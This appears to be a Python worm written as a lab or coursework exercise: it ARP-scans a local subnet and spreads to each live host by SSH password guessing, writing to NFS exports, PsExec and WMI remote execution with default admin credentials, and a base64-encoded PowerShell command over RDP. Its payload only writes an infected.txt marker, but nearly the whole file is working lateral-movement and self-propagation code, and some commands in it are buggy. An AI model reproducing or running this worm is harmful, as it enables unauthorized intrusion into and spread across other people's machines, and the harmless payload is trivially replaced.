# Imports ARP, Ether, and srp from the scapy library, which is used for network scanning and packet manipulation.
from scapy.all import ARP, Ether, srp
# Used for SSH connections
import paramiko
import threading
import os
# Imports the wmi module for interacting with Windows Management Instrumentation.
import wmi
# Imports the win32net module for network-related operations on Windows.
import win32net
# Imports the win32api module for various Windows API interactions.
import win32api
# Imports the pythoncom module for COM operations on Windows.
import pythoncom
# Imports the base64 module for encoding/decoding data in base64.
import base64
import socket

# Defines a function that writes a file named infected.txt indicating the system has been infected on OUR machine.
def payload():
    # Opens a file named infected.txt in write mode.
    with open("infected.txt", "w") as f:
        f.write("This system has been infected.")
        print("Payload executed: infected.txt created.")

# Defines a function that returns the worm code as a string.
# The worm code defines a payload function similar to the one above, which creates an infected.txt file in the user's home directory.
def generate_worm_code():
    return '''import os

def payload():
    # find home directory and infect in home directory of the target user
    home_dir = os.path.expanduser("~")
    infected_file = os.path.join(home_dir, "infected.txt")
    with open(infected_file, "w") as f:
        f.write("This system has been infected.")
        print("Payload executed: infected.txt created")


def main():
    payload()

if __name__ == "__main__":
    main()
'''

# Defines a function to spread the worm via SSH.
def spread_ssh(target_ip):
    try:
        # Prints a message indicating the target IP for the SSH exploit.
        print(f"Attempting SSH exploit on {target_ip}")
        # Defines the username and a list of passwords to try.
        username = "kali"
        passwords = ["12345", "1234"]
        # Creates an SSH client.
        client = paramiko.SSHClient()
        # Sets the policy to add the server's host key automatically.
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy)
        # Generates the worm code.
        worm_code = generate_worm_code()
        # Iterates over the list of passwords.
        for password in passwords:
            try:
                # Tries to connect to the target IP using the current password.
                client.connect(target_ip, username=username, password=password)
                # Opens an SFTP session.
                sftp = client.open_sftp()
                # Uploads the worm code to the target.
                with sftp.file("/tmp/worm.py", "w") as f:
                    f.write(worm_code)
                sftp.close()
                # Executes the worm code on the target.
                stdin, stdout, stderr = client.exec_command("python3 /tmp/worm.py")
                stdout_output = stdout.read().decode()
                stderr_output = stderr.read().decode()
                print(f"SSH exploit succeed on {target_ip} with password {password}")
                print(f"STDOUT: {stdout_output}")

                if stderr_output:
                    print(f"STDERR: {stderr_output}")
                # Retrieves the home directory of the user.
                stdin, stdout, stderr = client.exec_command("echo $HOME")
                home_dir = stdout.read().decode().strip()
                infected_file = f"{home_dir}/infected.txt"

                sftp = client.open_sftp()
                try:
                    # Checks if the infected.txt file exists in the home directory.
                    sftp.stat(infected_file)
                    print(f"{infected_file} exists on {target_ip}")
                except FileNotFoundError:
                    print(f"{infected_file} does not exist on {target_ip}")
                sftp.close()
                # Breaks out of the loop if the connection is successful and the file is found.
                break
            # Continues to the next password if authentication fails.
            except paramiko.AuthenticationException:
                continue
    except Exception as e:
        print(f"Error in SSH exploit: {e}")

# Defines a function to spread the worm via NFS.
def nfs_spread(target_ip):
    try:
        # Prints a message indicating the target IP for the NFS exploit.
        print(f"Attemping an NFS exploit on {target_ip}")
        # Lists the NFS exports of the target
        os.system(f"showmount -e {target_ip}")
        # Mounts the NFS share.
        os.system(f"mount -t nfs {target_ip}:/export /mnt")
        payload = generate_worm_code()
        # Writes the worm code to the mounted share.
        with open("/mnt/worm.py", "w") as f:
            f.write(payload)
        # Unmounts the NFS share.
        os.system("unmount /mnt") 
        # Prints a success message if the exploit succeeds.
        print(f"NFS exploit succeeded on {target_ip}")
    # Catches any exceptions and prints an error message
    except Exception as e:
        print(f"Error in NFS exploit: {e}")

# Defines a function to spread the worm via PsExec.
def psexec_lateral_movement(target_ip, username, password):
    try:
        # Prints a message indicating the target IP for the PsExec exploit.
        print(f"Attempting PsExec lateral movement on {target_ip}")
        payload = generate_worm_code()
        # Writes the worm code to a batch file.
        with open("worm.bat", "w") as f:
            f.write(payload)
        # Executes the worm code on the target using PsExec.
        os.system(f"psexec \\\\{target_ip} -u {username} -p {password} -c worm.py")
        # Prints a success message if the exploit succeeds.
        print(f"PsExec lateral movement succeeded on {target_ip}")
    # Catches any exceptions and prints an error message
    except Exception as e:
        print(f"Error in PsExec exploit: {e}")

# Defines a function to spread the worm via WMI.
def wmi_lateral_movement(target_ip, username, password):
    try:
        print(f"Attempting WMI lateral movement on {target_ip}")
        # Initializes COM libraries for WMI interactions.
        pythoncom.CoInitialize()
        # Connects to the target IP using WMI.
        connection = wmi.WMI(target_ip, user=username, password=password)
        process_startup = connection.Win32_ProcessStartup.new()
        # Creates a process on the target to write the infected.txt file.
        process_id, result = connection.Win32_Process.Create(CommandLine="cmd.exe /c 'echo This system is infected. > infected.txt'", ProcessStartUpInformation = process_startup)
        # Checks if the process creation was successful.
        if result == 0:
            # Prints a success message if the exploit succeeds.
            print(f"WMI lateral movement succeeded on {target_ip}, process ID: {process_id}")
        # if process creation failed
        else:
            print(f"WMI lateral movement failed on {target_ip}, errror code: {result}")
    except Exception as e:
        print(f"Error in WMI lateral movement")

# Defines a function to spread the worm via RDP.
def spread_rdp(target_ip):
    try:
        print(f"Attemping RDP exploit on {target_ip}")

        # Defines a PowerShell script to create the infected.txt file.
        powershell_script = '''
        $path = 'C:\\infected.txt';
        $content = 'This system is infected.';
        New-Item -Path $path -ItemType 'file' -Value $content;
        '''
        # Encodes the PowerShell script in base64.
        encoded_script = base64.b64encode(powershell_script.encode("utf-16le")).decode()

        # Constructs the PowerShell command to be executed on the target.
        payload = f'''
        powershell -EncodedCommand {encoded_script}
        '''
        # Defines the username and password for RDP.
        username = "admin"
        password = "admin"

        # Stores the RDP credentials.
        os.system(f"cmdkey /generic:TERMSRV/{target_ip} /user:{username} /pass:{password}")
        # Starts an RDP session to the target.
        os.system(f"mstsc /v:{target_ip} /admin /f")
        # Executes the PowerShell command on the target.
        os.system(f"psexec \\\\{target_ip} -u {username} -p {password} {payload}")
        # Prints a success message if the exploit succeeds.
        print(f'RDP exploit executed on {target_ip}')
    except Exception as e:
        print(f"Error in RDP exploit: {e}")

    

# Defines a function to scan the network for alive hosts.
def scan_network(ip_range):
    # Initializes an empty list to store the IP addresses of alive hosts.
    alive_hosts = []
    
    # Creates an ARP request packet for the specified IP range.
    arp = ARP(pdst=ip_range)
    # Creates an Ethernet frame with a broadcast destination address.
    ether = Ether(dst="ff:ff:ff:ff:ff:ff")
    # Combines the Ethernet frame and ARP request into a single packet.
    packet = ether/arp
    # Sends the packet and receives responses, with a timeout of 2 seconds.
    result = srp(packet, timeout=2, verbose=0)[0]
    # Iterates over the responses.
    for sent, received in result:
        # Adds the IP address of each responding host to the list.
        alive_hosts.append(received.psrc)
    # Returns the list of alive hosts.
    return alive_hosts

def main():
    # Executes the initial payload to create the infected.txt file.
    payload()
    # Scans the network for alive hosts in the specified IP range.
    target_ips = scan_network("192.168.0.0/24")
    # Checks if no targets are found.
    if not target_ips:
        print("No target found.")
        return
    print(f'Targets found: {target_ips}') # Prints the list of found targets.
    # Iterates over the list of target IPs.
    for ip in target_ips:
        # Starts a new thread to spread the worm via SSH to the target.
        threading.Thread(target=spread_ssh, args=(ip,)).start()
        # Starts a new thread to spread the worm via NFS to the target.
        threading.Thread(target=nfs_spread, args=(ip,)).start()
        # Starts a new thread to spread the worm via PsExec to the target.
        threading.Thread(target=psexec_lateral_movement, args=(ip, "admin", "admin")).start()
        # Starts a new thread to spread the worm via WMI to the target.
        threading.Thread(target=wmi_lateral_movement, args=(ip, "admin", "admin")).start()
        # Starts a new thread to spread the worm via RDP to the target.
        threading.Thread(target=spread_rdp, args = (ip,)).start()

# WMI is not enabled in a start up, however psExec works, and SSH works if server is started up on kali linux


if __name__ == "__main__":
    main()